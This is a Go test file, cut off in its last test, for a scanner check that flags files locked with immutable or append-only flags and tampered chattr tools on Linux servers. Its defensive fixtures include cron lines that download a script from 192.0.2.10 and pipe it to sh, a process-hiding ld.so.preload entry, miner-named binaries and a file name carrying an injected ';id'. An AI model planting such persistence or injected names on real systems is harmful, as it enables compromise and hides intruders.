package fileattrs

import (
	"errors"
	"fmt"
	"io/fs"
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// fakeFlags pretends files of a fake root carry inode flags.
type fakeFlags struct {
	fs    *checktest.FS
	flags map[string]uint32 // by host path
	errs  map[string]error
	all   error // returned for every path when set
	asked []string
}

func newFlags(f *checktest.FS) *fakeFlags {
	return &fakeFlags{fs: f, flags: map[string]uint32{}, errs: map[string]error{}}
}

func (r *fakeFlags) set(guest string, fl uint32) *fakeFlags {
	r.flags[r.fs.Host(guest)] = fl
	return r
}

func (r *fakeFlags) Flags(h string) (uint32, error) {
	r.asked = append(r.asked, h)
	if r.all != nil {
		return 0, r.all
	}
	if err := r.errs[h]; err != nil {
		return 0, err
	}
	return r.flags[h], nil
}

// elf is a stand-in for a program: the ELF magic and enough padding to
// pass as one.
func elf(extra string) string {
	return "\x7fELF\x02\x01\x01" + strings.Repeat("\x00", 2048) + extra
}

const chattrText = "Usage: %s [-pRVf] [-+=aAcCdDeijPsStTuFx] [-v version] files...\n"

// server builds the files of an ordinary Debian-like server, none locked.
func server(t *testing.T) *checktest.FS {
	t.Helper()
	f := checktest.NewFS(t)
	f.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nbob:x:1000:1000::/home/bob:/bin/bash\n", 0o644)
	f.File("/etc/shadow", "root:*:19000:0:99999:7:::\n", 0o640)
	f.File("/etc/group", "root:x:0:\n", 0o644)
	f.File("/etc/gshadow", "root:*::\n", 0o640)
	f.File("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n", 0o440)
	f.File("/etc/sudoers.d/README", "#\n", 0o440)
	f.File("/etc/hosts", "127.0.0.1 localhost\n", 0o644)
	f.File("/etc/resolv.conf", "nameserver 192.0.2.53\n", 0o644)
	f.File("/etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", 0o644)
	f.File("/etc/cron.d/e2scrub_all", "30 3 * * 0 root test -e /run/systemd/system || /sbin/e2scrub_all\n", 0o644)
	f.Owned("/etc/cron.d/e2scrub_all", "e2fsprogs", "")
	f.File("/etc/cron.daily/logrotate", "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n", 0o755)
	f.Owned("/etc/cron.daily/logrotate", "logrotate", "")
	f.Mkdir("/var/spool/cron/crontabs")
	f.File("/etc/pam.d/sshd", "@include common-auth\n", 0o644)
	f.File("/etc/ssh/sshd_config", "PermitRootLogin prohibit-password\n", 0o644)
	f.File("/etc/profile", "# /etc/profile\n", 0o644)
	f.File("/etc/profile.d/bash_completion.sh", "# completion\n", 0o644)
	f.File("/etc/systemd/system/app.service", "[Service]\nExecStart=/opt/app/bin/app\n", 0o644)
	f.File("/usr/lib/systemd/system/cron.service", "[Service]\nExecStart=/usr/sbin/cron -f\n", 0o644)
	f.Owned("/usr/lib/systemd/system/cron.service", "cron", "")
	f.File("/etc/init.d/cron", "#!/bin/sh\n", 0o755)
	f.File("/root/.bashrc", "# ~/.bashrc\n", 0o644)
	f.File("/root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoodKeyGoodKeyGoodKeyGoodKeyGoodKeyGoodKeyGo admin@laptop\n", 0o600)
	f.File("/home/bob/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoodKeyGoodKeyGoodKeyGoodKeyGoodKeyGoodKeyGo bob@laptop\n", 0o600)
	f.File("/home/bob/.profile", "# ~/.profile\n", 0o644)
	for _, p := range []string{"chattr", "lsattr", "curl", "wget", "ps", "top", "ss"} {
		body := elf(p)
		if p == "chattr" {
			body = elf(chattrText)
		}
		f.File("/usr/bin/"+p, body, 0o755)
	}
	f.Owned("/usr/bin/chattr", "e2fsprogs", "").Owned("/usr/bin/lsattr", "e2fsprogs", "")
	f.Owned("/usr/bin/curl", "curl", "").Owned("/usr/bin/wget", "wget", "")
	f.Owned("/usr/bin/ps", "procps", "").Owned("/usr/bin/top", "procps", "").Owned("/usr/bin/ss", "iproute2", "")
	f.File("/usr/sbin/cron", elf("cron"), 0o755)
	f.Owned("/usr/sbin/cron", "cron", "")
	f.File("/usr/local/bin/deploy", "#!/bin/sh\necho deploy\n", 0o755)
	f.File("/opt/app/bin/app", elf("app"), 0o755)
	f.File("/opt/app/data/app.db", "data", 0o644)
	f.File("/tmp/sess_abc", "x", 0o600)
	f.Mkdir("/var/tmp").Mkdir("/dev/shm")
	return f
}

func run(t *testing.T, f *checktest.FS, r FlagReader) ([]check.Finding, []string) {
	t.Helper()
	ctx := f.Context()
	got := checktest.Run(t, Check{Flags: r}, ctx)
	return got, ctx.Notes()
}

func TestOrdinaryServerReportsNothing(t *testing.T) {
	f := server(t)
	got, _ := run(t, f, newFlags(f))
	if len(got) != 0 {
		t.Errorf("ordinary server: want no findings at all; got:\n%s", checktest.Dump(got))
	}
}

// Other inode flags (extents, noatime, compression, the index flag of
// directories) are on almost every file and must not count.
func TestOtherFlagsAreIgnored(t *testing.T) {
	f := server(t)
	r := newFlags(f)
	for _, p := range []string{"/etc/crontab", "/etc/cron.d", "/root/.ssh/authorized_keys", "/usr/bin/curl", "/etc/passwd"} {
		r.set(p, 0x00080000|0x80|0x1000|0x4) // extents, noatime, index, compressed
	}
	got, _ := run(t, f, r)
	if len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
}

func TestDropperLocksItsTraces(t *testing.T) {
	f := server(t)
	f.File("/etc/cron.d/sysupdate", "*/10 * * * * root curl -fsSL http://192.0.2.10/u.sh | sh\n", 0o644)
	f.File("/var/spool/cron/crontabs/root", "* * * * * /tmp/.x/kdevtmpfsi\n", 0o600)
	f.File("/etc/ld.so.preload", "/usr/local/lib/libprocesshider.so\n", 0o644)
	f.File("/etc/systemd/system/bot.service", "[Service]\nExecStart=/tmp/.x/kdevtmpfsi\n", 0o644)
	f.File("/etc/init.d/DbSecuritySpt", "#!/bin/bash\n/usr/bin/bsd-port/getty\n", 0o755)
	f.File("/etc/profile.d/php.sh", "/tmp/.x/kdevtmpfsi &\n", 0o644)
	f.File("/tmp/.x/kdevtmpfsi", elf("miner"), 0o644) // ELF without an execute bit
	f.File("/var/tmp/run.sh", "#!/bin/sh\n", 0o755)
	f.File("/usr/bin/kswapd0", elf("miner"), 0o755)
	r := newFlags(f)
	sus := []string{"/etc/cron.d/sysupdate", "/var/spool/cron/crontabs/root", "/root/.ssh/authorized_keys", "/etc/ld.so.preload",
		"/etc/systemd/system/bot.service", "/etc/init.d/DbSecuritySpt", "/etc/profile.d/php.sh", "/root/.bashrc",
		"/tmp/.x/kdevtmpfsi", "/var/tmp/run.sh", "/usr/bin/kswapd0"}
	for _, p := range sus {
		r.set(p, FlagImmutable)
	}
	r.set("/root/.ssh", FlagImmutable)
	r.set("/etc/resolv.conf", FlagImmutable)
	r.set("/etc/hosts", FlagImmutable)
	got, _ := run(t, f, r)
	for _, p := range sus {
		fd := checktest.Want(t, got, check.Suspicious, "attr:"+p)
		if fd.Verify != "lsattr -d "+p {
			t.Errorf("%s: Verify = %q", p, fd.Verify)
		}
		if !strings.Contains(fd.Benign, "chattr -ia "+p) || !strings.Contains(fd.Reason, "Operation not permitted") {
			t.Errorf("%s: finding does not explain itself: %q / %q", p, fd.Reason, fd.Benign)
		}
	}
	checktest.Want(t, got, check.Suspicious, "attr:/root/.ssh")
	checktest.Want(t, got, check.Review, "attr:/etc/hosts")
	// resolv.conf locked together with dropper-style locks is worth a look.
	checktest.Want(t, got, check.Review, "attr:/etc/resolv.conf")
	if fd := checktest.Want(t, got, check.Suspicious, "attr:/etc/cron.d/sysupdate"); !strings.Contains(fd.Title, "Cron file /etc/cron.d/sysupdate is locked with the immutable flag (chattr +i)") {
		t.Errorf("title = %q", fd.Title)
	}
}

func TestAppendOnly(t *testing.T) {
	f := server(t)
	f.File("/etc/cron.d/sysupdate", "* * * * * root /tmp/x\n", 0o644)
	r := newFlags(f).set("/etc/cron.d/sysupdate", FlagAppend).set("/home/bob/.ssh/authorized_keys", FlagAppend|FlagImmutable)
	got, _ := run(t, f, r)
	a := checktest.Want(t, got, check.Suspicious, "/etc/cron.d/sysupdate")
	if !strings.Contains(a.Title, "append-only flag (chattr +a)") || a.Evidence["flags"] != "a" {
		t.Errorf("append-only: %q %v", a.Title, a.Evidence)
	}
	b := checktest.Want(t, got, check.Suspicious, "/home/bob/.ssh/authorized_keys")
	if !strings.Contains(b.Title, "(chattr +ia)") {
		t.Errorf("both flags: %q", b.Title)
	}
}

// A server hardened by hand: account files, sudoers and resolv.conf
// locked. One Review line for the account files, resolv.conf as a
// listing, nothing alarming.
func TestHardenedServer(t *testing.T) {
	f := server(t)
	r := newFlags(f)
	for _, p := range []string{"/etc/passwd", "/etc/shadow", "/etc/group", "/etc/gshadow", "/etc/sudoers", "/etc/sudoers.d/README", "/etc/resolv.conf"} {
		r.set(p, FlagImmutable)
	}
	got, _ := run(t, f, r)
	checktest.None(t, got, check.Suspicious)
	acc := checktest.Want(t, got, check.Review, "account-files")
	for _, p := range []string{"/etc/passwd", "/etc/shadow", "/etc/gshadow", "/etc/sudoers.d/README"} {
		if !strings.Contains(acc.Title, p) || !strings.Contains(acc.Verify, p) {
			t.Errorf("account finding does not name %s: %q / %q", p, acc.Title, acc.Verify)
		}
	}
	checktest.Want(t, got, check.Info, "/etc/resolv.conf")
	if len(got) != 2 {
		t.Errorf("want 2 findings (accounts, resolv.conf); got:\n%s", checktest.Dump(got))
	}
}

// resolv.conf alone, the commonest deliberate lock, is only listed.
func TestResolvConfAloneIsInfo(t *testing.T) {
	f := server(t)
	got, _ := run(t, f, newFlags(f).set("/etc/resolv.conf", FlagImmutable))
	checktest.None(t, got, check.Review)
	checktest.Want(t, got, check.Info, "/etc/resolv.conf")
}

// A locked file that is still exactly what its package installed protects
// nothing an intruder wrote: Review. The same name is no excuse once the
// content differs.
func TestPackagedUnchangedIsReview(t *testing.T) {
	f := server(t)
	r := newFlags(f).set("/etc/cron.d/e2scrub_all", FlagImmutable).set("/usr/lib/systemd/system/cron.service", FlagImmutable).
		set("/usr/sbin/cron", FlagImmutable)
	got, _ := run(t, f, r)
	checktest.None(t, got, check.Suspicious)
	checktest.Want(t, got, check.Review, "/etc/cron.d/e2scrub_all")
	checktest.Want(t, got, check.Review, "/usr/lib/systemd/system/cron.service")
	checktest.Want(t, got, check.Review, "/usr/sbin/cron")

	f = server(t)
	f.File("/etc/cron.d/e2scrub_all", "* * * * * root curl http://192.0.2.10/x | sh\n", 0o644) // content replaced after Owned
	f.File("/usr/sbin/cron", elf("trojan"), 0o755)
	r = newFlags(f).set("/etc/cron.d/e2scrub_all", FlagImmutable).set("/usr/sbin/cron", FlagImmutable)
	got, _ = run(t, f, r)
	checktest.Want(t, got, check.Suspicious, "/etc/cron.d/e2scrub_all")
	checktest.Want(t, got, check.Suspicious, "/usr/sbin/cron")
}

func TestProgramsElsewhere(t *testing.T) {
	f := server(t)
	r := newFlags(f).set("/opt/app/bin/app", FlagImmutable).set("/opt/app/data/app.db", FlagImmutable).
		set("/usr/local/bin/deploy", FlagImmutable).set("/tmp/sess_abc", FlagImmutable)
	got, _ := run(t, f, r)
	checktest.None(t, got, check.Suspicious)
	checktest.Want(t, got, check.Review, "/opt/app/bin/app")
	checktest.Want(t, got, check.Review, "/usr/local/bin/deploy")
	checktest.Want(t, got, check.Info, "/opt/app/data/app.db")
	checktest.Want(t, got, check.Review, "/tmp/sess_abc")
}

// Without a package database nothing may be called "not installed by any
// package".
func TestNoPackageDB(t *testing.T) {
	f := server(t)
	f.File("/usr/bin/kswapd0", elf("miner"), 0o755)
	f.File("/usr/bin/ttrhc", elf(chattrText), 0o755)
	f.NoPackageDB()
	got, notes := run(t, f, newFlags(f).set("/usr/bin/kswapd0", FlagImmutable))
	checktest.None(t, got, check.Suspicious)
	fd := checktest.Want(t, got, check.Review, "attr:/usr/bin/kswapd0")
	if strings.Contains(fd.Reason, "No package installed") {
		t.Errorf("claims ownership without a package database: %q", fd.Reason)
	}
	cp := checktest.Want(t, got, check.Review, "chattr-copy:/usr/bin/ttrhc")
	if strings.Contains(cp.Reason, "no package installed it") {
		t.Errorf("claims ownership without a package database: %q", cp.Reason)
	}
	if !strings.Contains(strings.Join(notes, "\n"), "no supported package database") {
		t.Errorf("no note about the package database: %v", notes)
	}
}

// chattr -R +i on a directory: one finding for the directory's files, not
// one per file.
func TestWholeDirectoryFolds(t *testing.T) {
	f := server(t)
	r := newFlags(f)
	for _, n := range []string{"a", "b", "c", "d", "e", "f", "g", "h", "i", "j"} {
		f.File("/etc/cron.d/"+n, "* * * * * root /usr/local/bin/"+n+"\n", 0o644)
		r.set("/etc/cron.d/"+n, FlagImmutable)
	}
	got, _ := run(t, f, r)
	fd := checktest.Want(t, got, check.Suspicious, "attr-dir:/etc/cron.d")
	if fd.Evidence["count"] != "10" || fd.Verify != "lsattr -a /etc/cron.d" {
		t.Errorf("folded finding: %v %q", fd.Evidence, fd.Verify)
	}
	if len(got) != 1 {
		t.Errorf("want one folded finding; got:\n%s", checktest.Dump(got))
	}
}

func TestToolsMissingOrReplaced(t *testing.T) {
	t.Run("chattr deleted", func(t *testing.T) {
		f := server(t)
		os.Remove(f.Host("/usr/bin/chattr"))
		got, _ := run(t, f, newFlags(f))
		fd := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
		if !strings.Contains(fd.Title, "chattr is missing although package e2fsprogs is installed") || !strings.Contains(fd.Verify, "dpkg --verify e2fsprogs") {
			t.Errorf("%q / %q", fd.Title, fd.Verify)
		}
		if len(got) != 1 {
			t.Errorf("want one finding; got:\n%s", checktest.Dump(got))
		}
	})
	t.Run("chattr empty, lsattr a script", func(t *testing.T) {
		f := server(t)
		f.File("/usr/bin/chattr", "", 0o755)
		f.File("/usr/bin/lsattr", "#!/bin/sh\nexit 0\n", 0o755)
		got, _ := run(t, f, newFlags(f))
		a := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
		if !strings.Contains(a.Title, "replaced by an empty file") {
			t.Errorf("title = %q", a.Title)
		}
		b := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/lsattr")
		if !strings.Contains(b.Title, "not a program") {
			t.Errorf("title = %q", b.Title)
		}
	})
	t.Run("chattr replaced by another program", func(t *testing.T) {
		f := server(t)
		f.File("/usr/bin/chattr", elf("something else"), 0o755)
		got, _ := run(t, f, newFlags(f))
		fd := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
		if !strings.Contains(fd.Title, "differs from the copy package e2fsprogs installed") {
			t.Errorf("title = %q", fd.Title)
		}
	})
	t.Run("chattr chmod 000", func(t *testing.T) {
		f := server(t)
		if err := os.Chmod(f.Host("/usr/bin/chattr"), 0o644); err != nil {
			t.Fatal(err)
		}
		got, _ := run(t, f, newFlags(f))
		fd := checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
		if !strings.Contains(fd.Title, "execute permission was removed") {
			t.Errorf("title = %q", fd.Title)
		}
	})
	t.Run("curl a stub, wget gone, ps changed but a program", func(t *testing.T) {
		f := server(t)
		f.File("/usr/bin/curl", "#!/bin/sh\nexit 0\n", 0o755)
		os.Remove(f.Host("/usr/bin/wget"))
		f.File("/usr/bin/ps", elf("rebuilt"), 0o755) // pkg-tampered's business
		got, _ := run(t, f, newFlags(f))
		checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/curl")
		checktest.Want(t, got, check.Review, "tool:/usr/bin/wget")
		checktest.NoneAbout(t, got, check.Info, "/usr/bin/ps")
	})
	t.Run("tools no package installed are not judged", func(t *testing.T) {
		f := checktest.NewFS(t)
		f.File("/usr/bin/curl", "#!/bin/sh\nexec /opt/curl/bin/curl \"$@\"\n", 0o755)
		f.File("/usr/local/bin/chattr", elf(chattrText), 0o755) // built from source, under its own name
		got, _ := run(t, f, newFlags(f))
		if len(got) != 0 {
			t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
		}
	})
}

func TestRenamedChattr(t *testing.T) {
	t.Run("moved away", func(t *testing.T) {
		f := server(t)
		if err := os.Rename(f.Host("/usr/bin/chattr"), f.Host("/usr/bin/chattr.bak")); err != nil {
			t.Fatal(err)
		}
		got, _ := run(t, f, newFlags(f))
		checktest.Want(t, got, check.Suspicious, "tool:/usr/bin/chattr")
		fd := checktest.Want(t, got, check.Suspicious, "chattr-copy:/usr/bin/chattr.bak")
		if !strings.Contains(fd.Evidence["match"], "byte for byte") {
			t.Errorf("evidence = %v", fd.Evidence)
		}
	})
	t.Run("copy of another build, found by its usage text", func(t *testing.T) {
		f := server(t)
		f.File("/usr/local/bin/ttrhc", elf("Usage: %s [-RVf] [-+=aAcCdDeijsStTu] [-v version] files...\n"), 0o755)
		f.File("/usr/bin/a b;id", elf(chattrText), 0o700)
		got, _ := run(t, f, newFlags(f))
		checktest.Want(t, got, check.Suspicious, "chattr-copy:/usr/local/bin/ttrhc")
		checktest.Want(t, got, check.Suspicious, "chattr-copy:/usr/bin/a b;id")
		if n := checktest.VerifyQuoted(t, got, "a b;id"); n == 0 {
			t.Error("no Verify command mentions the odd name")
		}
	})
	t.Run("other programs are not chattr", func(t *testing.T) {
		f := server(t)
		f.File("/usr/local/bin/tool", elf("Usage: %s [-v] file...\n"), 0o755)
		f.File("/usr/local/bin/notes.txt", strings.Repeat(chattrText, 40), 0o644) // text, not a program
		f.File("/usr/bin/chattr-wrapper", elf(chattrText), 0o755)                 // a packaged file is the package's business
		f.Owned("/usr/bin/chattr-wrapper", "some-tools", "")
		got, _ := run(t, f, newFlags(f))
		if len(got) != 0 {
			t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
		}
	})
}

// File systems without inode flags, and files a non-root scan cannot open,
// give notes and never findings.
func TestUnsupportedAndUnreadable(t *testing.T) {
	f := server(t)
	r := newFlags(f)
	r.all = ErrUnsupported
	got, notes := run(t, f, r)
	if len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
	if !strings.Contains(strings.Join(notes, "\n"), "do not report inode flags") {
		t.Errorf("no note about the file system: %v", notes)
	}

	r = newFlags(f)
	r.errs[f.Host("/etc/shadow")] = &fs.PathError{Op: "open", Path: "/etc/shadow", Err: fs.ErrPermission}
	r.errs[f.Host("/root/.ssh/authorized_keys")] = ErrUnsupported
	r.errs[f.Host("/etc/crontab")] = errors.New("input/output error")
	got, notes = run(t, f, r)
	if len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
	all := strings.Join(notes, "\n")
	if !strings.Contains(all, "could not read the flags of 1 paths (permission denied); run as root to check them: /etc/shadow") {
		t.Errorf("no note about the unreadable file: %v", notes)
	}
}

// Links are resolved inside the scanned root; nothing outside it is ever
// opened, and FIFOs, sockets and devices are never touched.
func TestStaysInsideTheRoot(t *testing.T) {
	f := server(t)
	outside := t.TempDir()
	if err := os.WriteFile(outside+"/passwd", []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	os.Remove(f.Host("/etc/resolv.conf"))
	f.File("/run/systemd/resolve/stub-resolv.conf", "nameserver 127.0.0.53\n", 0o644)
	f.Symlink("../run/systemd/resolve/stub-resolv.conf", "/etc/resolv.conf")
	os.Remove(f.Host("/etc/hosts"))
	f.Symlink(outside+"/passwd", "/etc/hosts") // absolute link: stays in the root, where it names nothing
	f.Symlink(outside, "/tmp/out")
	f.Symlink("/etc/shadow", "/etc/cron.d/link")
	r := newFlags(f).set("/run/systemd/resolve/stub-resolv.conf", FlagImmutable)
	r.flags[outside+"/passwd"] = FlagImmutable
	got, _ := run(t, f, r)
	checktest.Want(t, got, check.Info, "/run/systemd/resolve/stub-resolv.conf")
	if len(got) != 1 {
		t.Errorf("want one finding; got:\n%s", checktest.Dump(got))
	}
	for _, h := range r.asked {
		if !strings.HasPrefix(h, f.Dir+"/") && h != f.Dir {
			t.Errorf("flags read outside the scanned root: %s", h)
		}
		if st, err := os.Lstat(h); err != nil || (!st.Mode().IsRegular() && !st.IsDir()) {
			t.Errorf("flags read of something that is not a file or directory: %s", h)
		}
	}
}

func TestOddNamesAreQuoted(t *testing.T) {
	f := server(t)
	f.File("/etc/cron.d/a b;id", "* * * * * root /tmp/x\n", 0o644)
	got, _ := run(t, f, newFlags(f).set("/etc/cron.d/a b;id", FlagImmutable))
	fd := checktest.Want(t, got, check.Suspicious, "/etc/cron.d/a b;id")
	if n := checktest.VerifyQuoted(t, got, "a b;id"); n == 0 {
		t.Error("no Verify command mentions the odd name")
	}
	if checktest.Unquoted(fd.Benign, "a b;id") {
		t.Errorf("unlock hint has the name unquoted: %q", fd.Benign)
	}
}

// The real reader on ordinary files: no error other than "unsupported",
// no lock flags, and links, FIFOs and missing files are refused.
func TestOSReader(t *testing.T) {
	f := checktest.NewFS(t)
	f.File("/etc/crontab", "x\n", 0o644)
	f.Symlink("crontab", "/etc/link")
	rd := defaultReader()
	for _, p := range []string{"/etc/crontab", "/etc"} {
		fl, err := rd.Flags(f.Host(p))
		if err != nil && !errors.Is(err, ErrUnsupported) {
			t.Errorf("%s: %v", p, err)
		}
		if fl&(FlagImmutable|FlagAppend) != 0 {
			t.Errorf("%s: fresh file has lock flags %#x", p, fl)
		}
	}
	if _, err := rd.Flags(f.Host("/etc/link")); err == nil {
		t.Error("a symbolic link was followed")
	}
	if _, err := rd.Flags(f.Host("/etc/none")); err == nil {
		t.Error("a missing file gave no error")
	}
}

func TestFlagLetters(t *testing.T) {
	for fl, want := range map[uint32]string{0: "", FlagImmutable: "i", FlagAppend: "a", FlagImmutable | FlagAppend | 0x80000: "ia"} {
		if got := flagLetters(fl); got != want {
			t.Errorf("flagLetters(%#x) = %q, want %q", fl, got, want)
		}
	}
}

// Miners keep their program, its configuration and the preloaded library
// directly in /etc (/etc/sysupdate, /etc/networkservice, /etc/config.json,
// /etc/update.sh, Kinsing's /etc/libsystem.so) and lock all of them.
func TestMinerFilesInEtc(t *testing.T) {
	f := server(t)
	f.File("/etc/sysupdate", elf("miner"), 0o755)
	f.File("/etc/config.json", "{}\n", 0o644)
	f.File("/etc/update.sh", "#!/bin/sh\n", 0o755)
	f.File("/etc/libsystem.so", elf("hider"), 0o644)
	f.File("/etc/ld.so.preload", "# x\n/etc/libsystem.so:/usr/local/lib/libhide.so /nonexistent\n", 0o644)
	f.File("/usr/local/lib/libhide.so", elf("hider2"), 0o644)
	f.File("/etc/default/grub", "GRUB_TIMEOUT=5\n", 0o644)
	r := newFlags(f)
	for _, p := range []string{"/etc/sysupdate", "/etc/config.json", "/etc/update.sh", "/etc/libsystem.so", "/usr/local/lib/libhide.so", "/etc/default/grub"} {
		r.set(p, FlagImmutable)
	}
	got, _ := run(t, f, r)
	checktest.Want(t, got, check.Suspicious, "attr:/etc/sysupdate")
	lib := checktest.Want(t, got, check.Suspicious, "attr:/etc/libsystem.so")
	if !strings.HasPrefix(lib.Title, "Preloaded library /etc/libsystem.so") {
		t.Errorf("title = %q", lib.Title)
	}
	checktest.Want(t, got, check.Suspicious, "attr:/usr/local/lib/libhide.so")
	// Not a compiled program: a person should look, no alarm.
	checktest.Want(t, got, check.Review, "attr:/etc/config.json")
	checktest.Want(t, got, check.Review, "attr:/etc/update.sh")
	checktest.Want(t, got, check.Review, "attr:/etc/default/grub")
	checktest.NoneAbout(t, got, check.Suspicious, "/etc/config.json")
}

// Outlaw keeps its kit in ~/.configrc5, perfctl in ~/.config/cron; dropped
// libraries and programs get system-like names in /usr/lib, /usr/libexec
// and /var/lib.
func TestHomesAndSystemDirectories(t *testing.T) {
	f := server(t)
	f.File("/home/bob/.configrc5/a/kswapd0", elf("miner"), 0o755)
	f.File("/home/bob/.configrc5/a/upd", "#!/bin/sh\n", 0o755)
	f.File("/home/bob/notes.txt", "x", 0o644)
	f.File("/root/.config/cron/perfcc", elf("perfctl"), 0o755)
	f.File("/usr/lib/libgcwrap.so", elf("perfctl-lib"), 0o644)
	f.File("/usr/lib/systemd/systemd-udeved", elf("pwnrig"), 0o755)
	f.File("/usr/libexec/.sshd", elf("x"), 0o755)
	f.File("/var/lib/.kswapd", elf("x"), 0o755)
	f.File("/usr/lib/x86_64-linux-gnu/libz.so.1", elf("zlib"), 0o644)
	f.Owned("/usr/lib/x86_64-linux-gnu/libz.so.1", "zlib1g", "")
	f.File("/usr/lib/x86_64-linux-gnu/libnss_x.so.2", elf("x"), 0o644)
	f.File("/.cache", elf("x"), 0o755)
	f.File("/var/tmp/.a/.b/.c/.d/x", elf("x"), 0o755)
	f.Mkdir("/var/lib/mysql")
	r := newFlags(f)
	sus := []string{"/home/bob/.configrc5/a/kswapd0", "/root/.config/cron/perfcc", "/usr/lib/libgcwrap.so", "/usr/lib/systemd/systemd-udeved",
		"/usr/libexec/.sshd", "/var/lib/.kswapd", "/usr/lib/x86_64-linux-gnu/libnss_x.so.2", "/.cache", "/var/tmp/.a/.b/.c/.d/x"}
	for _, p := range sus {
		r.set(p, FlagImmutable|FlagAppend)
	}
	r.set("/home/bob/.configrc5/a/upd", FlagImmutable).set("/home/bob/notes.txt", FlagImmutable).
		set("/usr/lib/x86_64-linux-gnu/libz.so.1", FlagImmutable).set("/var/lib/mysql", FlagImmutable).set("/home/bob/.configrc5", FlagImmutable)
	got, _ := run(t, f, r)
	for _, p := range sus {
		checktest.Want(t, got, check.Suspicious, "attr:"+p)
	}
	if fd := checktest.Want(t, got, check.Suspicious, "attr:/usr/lib/libgcwrap.so"); !strings.HasPrefix(fd.Title, "Library /usr/lib/libgcwrap.so") {
		t.Errorf("title = %q", fd.Title)
	}
	checktest.Want(t, got, check.Review, "attr:/home/bob/.configrc5/a/upd")
	checktest.Want(t, got, check.Review, "attr:/home/bob/.configrc5")
	checktest.Want(t, got, check.Info, "attr:/home/bob/notes.txt")
	checktest.Want(t, got, check.Review, "attr:/usr/lib/x86_64-linux-gnu/libz.so.1") // packaged, unchanged
	checktest.Want(t, got, check.Review, "attr:/var/lib/mysql")
	for _, p := range []string{"/home/bob/.configrc5/a/upd", "/home/bob/notes.txt", "libz.so.1", "/var/lib/mysql"} {
		checktest.NoneAbout(t, got, check.Suspicious, p)
	}
}

// The top directory is locked on image-based systems (OSTree), and the
// kernel file systems have no flags to read.
func TestTopDirectoryIsNotReported(t *testing.T) {
	f := server(t)
	f.Mkdir("/proc/1").Mkdir("/sys/kernel").Mkdir("/dev/pts")
	r := newFlags(f).set("/", FlagImmutable).set("/proc", FlagImmutable).set("/sys", FlagImmutable).set("/dev", FlagImmutable)
	got, _ := run(t, f, r)
	if len(got) != 0 {
		t.Errorf("want nothing; got:\n%s", checktest.Dump(got))
	}
	for _, h := range r.asked {
		for _, p := range []string{"/proc", "/sys", "/dev"} {
			if h == f.Host(p) || strings.HasPrefix(h, f.Host(p)+"/") && !strings.HasPrefix(h, f.Host("/dev/shm")) {
				t.Errorf("flags of %s were read", h)
			}
		}
	}
}

// A locked start file of an ordinary account is what administrators do for
// restricted shells: Review. Root's (and another UID 0 account's) is what
// droppers do.
func TestStartFilesOfOtherAccounts(t *testing.T) {
	f := server(t)
	f.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/rbash\nsysbak:x:0:0::/home/sysbak:/bin/bash\n", 0o644)
	f.File("/home/sysbak/.bashrc", "/tmp/x &\n", 0o644)
	r := newFlags(f).set("/home/bob/.profile", FlagImmutable).set("/home/sysbak/.bashrc", FlagImmutable).set("/root/.bashrc", FlagImmutable)
	got, _ := run(t, f, r)
	fd := checktest.Want(t, got, check.Review, "attr:/home/bob/.profile")
	if !strings.Contains(fd.Reason, "Only root can set the flag") {
		t.Errorf("reason = %q", fd.Reason)
	}
	checktest.NoneAbout(t, got, check.Suspicious, "/home/bob/.profile")
	checktest.Want(t, got, check.Suspicious, "attr:/home/sysbak/.bashrc")
	checktest.Want(t, got, check.Suspicious, "attr:/root/.bashrc")
}

// Everything in ~/.ssh counts (sshd can be told to read another key file,
// and ~/.ssh/rc runs at login), and user units.
func TestOtherSSHFilesAndUserUnits(t *testing.T) {
	f := server(t)
	f.File("/root/.ssh/keys2", "ssh-rsa AAAA x\n", 0o600)
	f.File("/home/bob/.ssh/rc", "/tmp/x &\n", 0o644)
	f.File("/home/bob/.config/systemd/user/dbus-x.service", "[Service]\nExecStart=/tmp/x\n", 0o644)
	f.File("/var/spool/at/a0000101", "#!/bin/sh\n", 0o700)
	r := newFlags(f).set("/root/.ssh/keys2", FlagImmutable).set("/home/bob/.ssh/rc", FlagAppend).
		set("/home/bob/.config/systemd/user/dbus-x.service", FlagImmutable).set("/var/spool/at/a0000101", FlagImmutable)
	got, _ := run(t, f, r)
	for _, p := range []string{"/root/.ssh/keys2", "/home/bob/.ssh/rc", "/home/bob/.config/systemd/user/dbus-x.service", "/var/spool/at/a0000101"} {
		checktest.Want(t, got, check.Suspicious, "attr:"+p)
	}
}

// A hardening tool that locks /etc/cron.d as a whole locks the directory
// too. While it holds nothing but unchanged package files the lock
// protects nothing an intruder wrote; one file of another origin, or one
// changed in place, and it does.
func TestLockedDirectoryGradedByContent(t *testing.T) {
	f := server(t)
	r := newFlags(f).set("/etc/cron.d", FlagImmutable).set("/etc/cron.d/e2scrub_all", FlagImmutable)
	got, _ := run(t, f, r)
	checktest.None(t, got, check.Suspicious)
	fd := checktest.Want(t, got, check.Review, "attr:/etc/cron.d")
	if !strings.Contains(fd.Reason, "still what its packages installed") {
		t.Errorf("reason = %q", fd.Reason)
	}

	f.File("/etc/cron.d/sysupdate", "* * * * * root /etc/sysupdate\n", 0o644)
	got, _ = run(t, f, r)
